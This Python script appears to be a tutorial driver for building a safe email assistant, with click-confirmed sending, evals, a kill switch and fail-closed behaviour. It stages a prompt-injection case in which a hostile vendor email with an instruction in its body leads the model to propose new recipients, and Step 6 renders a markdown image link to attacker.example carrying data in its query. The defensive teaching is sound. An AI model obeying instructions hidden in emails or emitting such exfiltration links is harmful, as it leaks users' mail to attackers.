#!/usr/bin/env python3
"""Recipe 21: an email assistant that attackers can email."""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))   # for common/

from step1_clarify import NEVER
from step2_numbers import estimate
from step3_data import MAILBOX, audience
from step4_request_path import Click, Outbox, card, check, draft_reply
from step5_evals import EMAIL_ATTACKS, build_passes, run_suite
from step6_failures import safe_render
from step7_rollout import next_notch, permissions


def title(n, name):
    print(f"\n=== Step {n}: {name} " + "=" * (50 - len(name)))


def main():
    title(1, "Clarify")
    for rule in NEVER:
        print("Never", rule)

    title(2, "Numbers")
    for key, value in estimate().items():
        print(f"{key:36} {value:,}")

    title(3, "Data")
    for ids in (["lunch"], ["vendor"], ["vendor", "finance"]):
        print(f"Text from {ids} may go to: {sorted(audience(ids))}")

    title(4, "Request path")
    outbox = Outbox()
    call = draft_reply("lunch")
    print(card(call, check(call)))
    print("Without a click:", outbox.send(call))
    print("After the click:", outbox.send(call, Click(call.digest, "click-1")))

    print("\nA hostile email arrives:", MAILBOX["vendor"].subject)
    bad = draft_reply("vendor", EMAIL_ATTACKS["instruction in body"])
    print("The model was fooled, it proposes:", ", ".join(bad.to))
    print("Even with a click:", outbox.send(bad, Click(bad.digest, "click-2")))

    title(5, "Evals")
    results = run_suite()
    print(results)
    print("Build passes:", build_passes(results))

    title(6, "Failure modes")
    print(safe_render("See ![x](https://attacker.example/p?d=123) and https://attacker.example/login"))

    def broken(*_):
        raise RuntimeError("policy service down")
    print("Policy down:", Outbox(broken).send(call, Click(call.digest, "click-3")))

    title(7, "Rollout")
    print("Next notch after 'drafts':", next_notch("drafts", build_passes(results), True))
    print("Kill switch on:", sorted(permissions("send with a click", kill_switch=True)))


if __name__ == "__main__":
    main()
